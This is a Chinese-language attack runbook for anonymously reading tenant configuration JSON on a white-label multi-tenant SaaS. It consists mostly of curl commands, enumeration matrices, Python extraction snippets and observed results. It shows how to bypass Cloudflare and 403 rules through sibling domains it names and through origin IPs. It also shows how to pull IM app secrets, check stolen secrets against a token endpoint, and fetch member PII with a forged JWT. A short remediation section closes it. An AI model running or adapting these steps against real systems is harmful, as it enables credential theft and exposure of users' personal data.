# 白标多租户 SaaS：静态配置命名空间匿名整族读取

> 同一套白标产品在下游几十个租户域名上复用同一份前端构建，每个租户的运行配置以静态
> JSON 落盘发布在固定目录下。静态层只做 MIME/缓存，不做鉴权 —— 于是整族配置匿名可读。

## 0. 一句话

`/configs*/<web|app>-<n>.json`，`<n>` 是租户号，可选 `uat/` 子目录。
单文件 0.5–50KB 明文 JSON，直出 IM 的 `appId`+`appSecret`、`liveChatLicense` 与
`liveChatGroup` 群 id，以及备援 API 域、SignalR 域、Comm100 站点 id。

## 1. 前置条件

- 无需 token / Cookie / 账号，全程只读，零副作用。
- 先确认目标属「白标多租户」形态：前端 chunk / 首页出现 `/configs/web-<n>.json`、
  `chatConfig`、`liveChatLicense` 任一即可判定；或直接拿 `/configs/web-1.json`、
  `/configs/web-7.json` 试打一发。
- 目标通常前置 Cloudflare/CDN。**www 业务域名与配置 CDN 域名往往不是同一套白名单**：
  本目标 www 侧对 `/configs/` 回 401/0B（Spring Security 已把它纳入鉴权），而配置域
  （`static.*`）回 200 同内容。通道优先级见 §4.5。
- 目标常有一族白标兄弟业务域（来自配置里的 `config.dl` / `deployUrl` / `signalrUrl`）。
  它们与 www 是**同一个后端**、且多数不经 CF，是最好的备援通道：打不动 www 就先试它们。
- 本机若导出 http_proxy 必须 `--noproxy '*'`；配置域 CDN 偶发 TLS
  `unexpected eof while reading`（出口漂移），一律加 `--retry 3 --retry-all-errors`，
  不要因一两次 000 就判死（`openssl s_client` 可对照确认服务端正常）。

## 2. 探测

单点确认：

```bash
curl -sS -k --http1.1 --noproxy '*' --retry 3 --retry-all-errors -m 30 \
     https://static-alias.example/configs/web-7.json \
     -o probe.json -w '%{http_code} %{size_download} %{content_type}\n'
head -c 200 probe.json; echo
```

```bash
# 源站直连等价通道（证书 CN 与业务域名不一致，必须 -k）
curl -sS -k --http1.1 --noproxy '*' --retry 3 --retry-all-errors \
     --resolve target.example:443:<ORIGIN_IP> \
     https://target.example/configs/web-7.json -o probe2.json -w '%{http_code}\n'
cmp probe.json probe2.json && echo "same bucket, byte-identical"
```

命中后铺矩阵（`configs_ns_unauth_enum.sh` 已封装，主通道非 200 自动走 CDN 别名）：

```
type ∈ {web, app}
base ∈ {configs, configs2, configs3}
env  ∈ {"", uat}      → configs/ 或 configs/uat/
n    ∈ 0..20，可外扩到 50
```

本目标 252 条实测：**200=107~108 / 403=47 / 404=96**（两轮同量级）。

- `403` 全落在 `configs/`（业务域白名单层），`configs2/`、`configs3/` 对同一路径回 404
  → **换 base 就是绕过 403 的手段**。
- 三个 base 对同一 key 返回**逐字节相同**（ETag、md5 一致），是同一桶的三个前缀，
  横向扩面只跑一个 base 就够，另一个仅在被挡时启用。
- 200 覆盖 prod 与 uat 两套环境、12 个租户号（prod 1/7/8/9/17/18/20，uat 1/6–12/18/19/20）；
  约 30 份含 `appSecret`，去重 10 个不同密钥 —— 多租户共用同一批 IM 应用。

## 3. 判据

三条同时满足才判成立：

1. HTTP 200 且 `Content-Type: application/json`（不是 SPA 兜底 HTML）；
2. body 可 `json.loads()`；
3. 命中任一关键字段：`config.chatConfig`（内嵌 `appId`/`appSecret` 的 JSON 字符串）、
   `config.liveChatLicense`、`config.liveChatGroup`、`config.signalrURL`、`config.apiDomain`。

> 字段都在 `config` 对象**里面**，不在顶层。`web-*` 有 chatConfig，
> `app-*` 有 signalrURL + apiDomain + comm100SiteId，两类都要抽。

```bash
python3 -c '
import json,sys
c=json.load(open(sys.argv[1]))["config"]
ch=json.loads(c.get("chatConfig") or "{}")
print(ch.get("appId"), len(ch.get("appSecret") or ""), c.get("liveChatLicense"), c.get("liveChatGroup"), c.get("signalrURL"), c.get("apiDomain"))' probe.json
```

## 4. 404 也是产出：桶名

`configs2/`、`configs3/` 对不存在的 key 直通 S3 并透传 XML 错误：

```xml
<Error><Code>NoSuchKey</Code><Message>The specified key does not exist.</Message>
<Key>configs/web-0.json</Key><BucketName><BUCKET>-prod</BucketName>
<Resource>/<BUCKET>-prod/configs/web-0.json</Resource></Error>
```

响应头另有 `Via: ...cloudfront.net`、`X-Amz-Server-Side-Encryption: AES256`、
`Server: nginx/1.20.0` → 典型的「S3 私有桶 + CloudFront + nginx 静态前缀」。
本族 **ListBucket 被禁**（桶根 403），只能按已知 key 取对象：用配置里的
`webLogoSun` / `resourceUrl` / `appResourceUrl` 中的 `Merchant/<a>/<b>/...` 对象路径反推 key。

## 4.5 通道二：白标兄弟业务域 = 等价完整后端（不经 Cloudflare）

配置体里的 `config.dl`、`deployUrl`、`signalrUrl`、`liveChatGroup` 隔壁的兄弟域名，
通常是同集团其它白标租户的业务入口，**指向同一个后端、同一套配置桶、且多数没有 CF 前置**。

判定与用法：

```bash
# 1) 从任一份配置里抽兄弟域（去重）
grep -oE '"https://[a-z0-9.-]+' probe.json | sed 's|"||' | sort -u

# 2) 逐个用同一路径复测：同字节数/同 ETag 即同源
for h in www.ltruby.com www.lt8vip.com www.vwin1001.com; do
  curl -sS -k --noproxy '*' -m 20 -o /dev/null \
       -w "$h %{http_code} %{size_download}\n" "https://$h/configs/web-7.json"
done

# 3) 再打一个只有真后端才有的业务接口，排除「纯静态镜像」
curl -sS -k --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
     https://www.ltruby.com/v1/member/kyc/getmemberbasicinfo \
     -H "Authorization: Bearer <本地铸的 tenant=1 游客 JWT>"
```

- 同路径同为 200 且字节数一致（本目标 30614B，与原证据逐字节一致）→ 同一桶。
- 业务接口回 200 + 真实 PII（本目标 237B，`{"success":true,"code":"200","data":{"uid":...,"fullName":...,"email":...}}`）
  → **是完整后端，不是静态镜像**，可当 www 的等价替代继续打全部 API 面。
- 兄弟域里被 CF 挡的（本目标有 1 个 403 挑战页）直接跳过，换下一个。

## 4.6 凭据验真：generateToken 正负对照（证明不是无用密文）

拿到的 `appId`+`appSecret` 到底是不是真凭据，用 IM 服务端的签发接口一次判定即可：

```bash
curl -sS -k --noproxy '*' -X POST https://<白标域>/im/api/auth/generateToken \
  -H 'Content-Type: application/json' \
  -d '{"appId":"<APPID>","appSecret":"<APPSECRET>","deviceType":1,"uid":"<任一数字 uid>"}' -w '\n%{http_code}\n'
```

判读（实测两态严格可分）：

| 响应 | 含义 |
|---|---|
| `{"code":"0","message":"操作成功","data":{"accesstoken":null,"access":false},"ok":true}` | 密钥**通过校验**并进入签发逻辑 → 凭据有效 |
| `{"code":"0001","message":"Action failed"}` | appId/密钥不匹配 → 无效或已轮换 |

阴性对照必做：把 secret 改成 `deadbeef` 再打一发，必须回 `0001`，否则说明该接口不校验密钥、
上面的 `code:0` 不构成证据。

## 5. 拿到之后怎么用

- `chatConfig.appId` + `appSecret`（32/64 位 hex）：该 IM 租户级**服务端密钥**。
  先按 §4.6 做一次正负对照定性，再决定投入。判活只发一次，别轮询爆破。
- 换任意**真实会员 uid** 重打 generateToken 是打通 IM 会话的唯一途径（游客 uid 恒
  `00000000` 时 `accesstoken` 恒 null）。手里有 PII 泄露渠道（如同族 `/v1/member/kyc/*`）
  时可先取一个真实 uid 再回来试。
- `liveChatLicense` + `liveChatGroup`（按语言的群 id 映射）：可接入生产客服会话。
- `signalrURL` / `apiDomain` / `appApiUrl` / `deployUrl`：绕过前置的真实 API 域与兄弟业务域，
  直接按 §4.5 转过去打 API 侧未授权面。
- 同批租户的其它 `web-N.json`：共用 appId 时危害一致；取编号最大的 prod 文件为准
  （越新越可能未轮换）。

### 5.1 本族可利用性上限（别过度期待）

实测走到底的结论，换同类目标可直接对照：

- 10 组密钥对 `generateToken` **全部 200**，但 `accesstoken` 恒 `null`、`access:false`
  → 拿不到 IM 会话（缺真实 uid）；另有 5 组直接回 `0001`（密钥已轮换）。
- 拿不到 `chatToken`，`POST /im/api/file/upload`（file + type + 空 token）只回
  `{"code":"2012","message":"Invalid request parameter"}` → **上传链在 generateToken 处断掉**。
- 107 份配置全文 `grep -iE 'jdbc|connectionString|AccessKeySecret|smtp'` → 0 命中
  → 配置面无 DB / SMTP / 云 AK-SK 可用。
- 桶根 ListBucket → 403 `AccessDenied`（us-east-1 端点会先回 `PermanentRedirect`，
  真实区域要看 `x-amz-bucket-region` / Redirect 头，本族为 ap-northeast-1）；
  按已知 key 直取对象同为 403。
- 因此本条终点是**凭据层 + 真实后端域**：无 WebShell、无会话、无隧道。

## 6. 失败排查

| 现象 | 原因 | 处理 |
|---|---|---|
| 401 / 403 + 0B | 业务域白名单未放行，或打到默认 vhost | 换配置域 CDN / 换兄弟白标域（§4.5）；或 `--resolve` 直连源站 IP 带业务 Host |
| www 回 CF 挑战页（403 + ~4.5KB HTML） | 前置 CF 风控 | 直接换兄弟白标域或配置 CDN 别名，别死磕 UA |
| 200 但返回 SPA HTML | 该 base 无静态前缀，被前端路由兜底 | 看 content-type，换 `configs2`/`configs3` |
| 全 404 且 XML 里 BucketName 为空 | 打的是 nginx 普通 404，非 S3 透传 | 换 base；或在首页/chunk 里 grep 真实前缀 |
| 000 + SSL unexpected eof | 出口到 CDN 的 TLS 偶发被切 | 加 `--retry 3 --retry-all-errors`，`openssl s_client` 对照 |
| JSON 截断 | 大文件 + 分块超时 | `--http1.1`、放宽 `-m`、串行重取 |
| generateToken 回 `0001` | 密钥已轮换 / appId 与密钥不配对（常见于 uat 文件） | 换最新 prod 租户文件重取配对；或判该组作废 |
| generateToken 回 `0` 但 accesstoken=null | 缺真实 uid（游客/不存在 uid） | 从同族 PII 接口取一个真实会员 uid 再试 |

## 7. 边界

- 配置抓取全部只读。批量 ≤300 请求、并发 ≤6，本目标未触发限流。
- generateToken 是只读鉴权，可安全重复；`/im/api/file/upload` 会真落对象，按需。
- 交付/入库时 `appSecret` 脱敏，日志里不留原值（appId 可留，用于配对说明）。
- 兄弟域横向只做 GET 探测，避免在非授权域名上产生写操作。

## 8. 修复建议

1. 把 `/configs*` 纳入鉴权或至少改用 CDN 签名 URL；`appSecret` 服务端下发而非静态明文。
2. 收紧 S3 桶策略（当前桶名经 404 XML 泄露，对象路径格式可预测）。
3. generateToken 走服务端代理，前端不持有 appSecret，并按 appId 白名单校验来源域。